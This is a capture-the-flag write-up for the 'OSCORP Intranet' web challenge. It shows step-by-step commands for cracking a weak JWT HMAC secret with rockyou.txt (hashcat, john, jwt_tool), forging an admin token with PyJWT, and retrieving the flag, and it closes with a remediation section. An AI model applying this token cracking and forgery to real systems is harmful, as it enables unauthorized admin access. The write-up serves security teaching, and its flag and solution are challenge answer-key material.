# OSCORP Intranet — Writeup

- **Category:** Web Exploitation
- **Difficulty:** Easy–Medium (~30 min)
- **Flag:** `ITFest26{gr33ng0bl1n_15_1n_r0cky0u}`
- **Bug class:** JWT — weak HMAC signing secret (`greengoblin`, present in rockyou.txt)

## TL;DR

Register an account (always `intern`), notice the approved "Project GOBLIN" you
cannot open, crack the JWT signing secret `greengoblin` with rockyou.txt,
re-sign a token with `"role":"admin"`, and open the approved project to read the
flag.

---

## Step 1 — Recon & register

Open the target (e.g. `http://TARGET:8090`). You land on the OSCORP corporate
landing page. Click **Sign In** → there is a **Register** link. Create an
account:

```bash
curl -s -c c.txt -X POST http://TARGET:8090/register \
  --data 'name=Gwen&username=gwen.stacy&password=hunter2'
```

You are logged in and redirected to `/dashboard`.

## Step 2 — Inspect the token

The app sets an `httpOnly` cookie named `token` — a JWT. Decode it (jwt.io or
base64):

```json
{"alg":"HS256","typ":"JWT"}
{"sub":"gwen.stacy","name":"Gwen","role":"intern","iat":...,"exp":...}
```

Key observation: `"role":"intern"`, signed with `HS256`.

## Step 3 — Find the restricted content

On `/dashboard` there are two sections:

- **Your Projects — Waiting for Approval**: your own projects (CRUD: submit,
  view, edit, delete).
- **Approved Projects**: lists `Project GOBLIN` (owner `norman.osborn`) — but an
  intern cannot open it.

Opening it returns **403**:

```
403 — Access Denied
This project is approved / classified. Only admin personnel may open it.
Your current role: intern.
```

That message tells you the goal: a valid JWT with `"role":"admin"`.

## Step 4 — Crack the signing secret

The token is HMAC-SHA256, so the secret can be brute-forced with a wordlist.
The classic choice is **rockyou.txt**.

Put the token on a single line, then run any of:

**hashcat** (mode 16500 = JWT):

```bash
TOKEN=$(grep token c.txt | awk '{print $NF}')
echo "$TOKEN" > token.txt
hashcat -m 16500 -a 0 token.txt rockyou.txt
```

**john**:

```bash
john --format=HMAC-SHA256 --wordlist=rockyou.txt token.txt
```

**jwt_tool**:

```bash
python3 jwt_tool.py "$TOKEN" -C -d rockyou.txt
```

All three recover the secret: **`greengoblin`**.

## Step 5 — Forge an admin token

Re-sign the payload with `role` set to `admin` (jwt.io, PyJWT, Node, jwt_tool):

```bash
pip install pyjwt
python3 - <<'EOF'
import jwt
print(jwt.encode({"sub":"gwen.stacy","name":"Gwen","role":"admin"},
                 "greengoblin", algorithm="HS256"))
EOF
```

## Step 6 — Get the flag

Send the forged token to the approved project:

```bash
FORGED="<paste-the-forged-token>"
curl -s -b "token=$FORGED" http://TARGET:8090/projects/1
```

The approved "Project GOBLIN" page renders its classified description with the
flag:

```
Project GOBLIN — approved
Owner: norman.osborn

Goblin Formula GL-42 — classified performance-enhancement serum.
...
Vault access code: ITFest26{gr33ng0bl1n_15_1n_r0cky0u}
```

> The flag reads in leetspeak: "greengoblin is in rockyou" — a hint at both the
> theme (Green Goblin / Oscorp) and the weakness (the secret lives in rockyou).

## One-shot solver

```bash
python3 solution/solve.py http://TARGET:8090 rockyou.txt
```

## Why other tricks don't work

- `alg:none`: the app verifies with `algorithms: ["HS256"]`, so an unsigned
  (`"alg":"none"`) token is rejected.
- RS↔HS confusion: same reason — only `HS256` is accepted and there is no
  public key to abuse.
- Registering as admin: registration always creates an `intern` account; the
  seeded admin `norman.osborn` has an unknown random password.
- SQL injection: queries use prepared statements (`db.prepare`).

## Fix

Use a strong, randomly-generated signing secret (e.g. `openssl rand -hex 32`)
stored outside the source. Prefer asymmetric signing (RS256/ES256) when the
verifier should not hold the signing key. Never ship a hardcoded or
human-guessable secret.
